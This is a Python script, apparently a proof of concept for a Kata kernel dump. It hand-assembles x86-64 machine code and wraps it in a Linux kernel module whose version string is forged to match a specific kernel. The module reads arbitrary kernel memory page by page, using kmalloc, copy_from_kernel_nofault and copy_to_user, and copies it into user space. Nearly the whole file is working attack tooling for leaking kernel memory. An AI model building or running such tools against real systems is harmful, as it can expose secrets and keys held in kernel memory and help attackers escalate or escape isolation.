#!/usr/bin/env python3
"""逐页可靠拷贝：kmalloc 暂存 + copy_from_kernel_nofault(吞缺页) + copy_to_user(SMAP 安全)
用法: mkdump4.py <src> <pages> <dst0> <kmalloc> <cfkn> <ctou> <out.ko>
"""
import struct, sys
sys.path.insert(0, "/home/user/Doubao/chats/38460098737462530/kata-kernel-dump/poc")
from mkko2 import build

def imm64(reg_op, v): return reg_op + struct.pack("<Q", v)

def code(src, npages, dst0, kmalloc, cfkn, ctou):
    c  = b"\x48\xc7\xc7\x00\x10\x00\x00"      # mov rdi, 0x1000
    c += b"\x48\xc7\xc6\xc0\x0c\x00\x00"      # mov rsi, 0xcc0 (GFP_KERNEL)
    c += imm64(b"\x48\xb8", kmalloc)          # mov rax, kmalloc
    c += b"\xff\xd0"                          # call rax
    c += b"\x48\x89\xc3"                      # mov rbx, rax  (暂存缓冲)
    for i in range(npages):
        c += b"\x48\x89\xdf"                                  # mov rdi, rbx
        c += imm64(b"\x48\xbe", src + i * 0x1000)              # mov rsi, src
        c += b"\x48\xba\x00\x10\x00\x00"                       # mov rdx, 0x1000
        c += imm64(b"\x48\xb8", cfkn) + b"\xff\xd0"            # call copy_from_kernel_nofault
        c += imm64(b"\x48\xbf", dst0 + i * 0x1000)             # mov rdi, dst
        c += b"\x48\x89\xde"                                   # mov rsi, rbx
        c += b"\x48\xba\x00\x10\x00\x00"                       # mov rdx, 0x1000
        c += imm64(b"\x48\xb8", ctou) + b"\xff\xd0"            # call copy_to_user
    c += b"\x31\xc0\xc3"
    return c

if __name__ == "__main__":
    src, npg, dst0 = int(sys.argv[1], 16), int(sys.argv[2], 0), int(sys.argv[3], 16)
    km, cf, cu, out = (int(sys.argv[4], 16), int(sys.argv[5], 16),
                       int(sys.argv[6], 16), sys.argv[7])
    c = code(src, npg, dst0, km, cf, cu)
    build(src, b"", out, "6.6.95.bck.4-rc6-amd64 SMP mod_unload modversions ",
          name=("px%05d" % (npg % 100000)).encode(), code=c)
    print("pages=%d code=%d bytes" % (npg, len(c)))
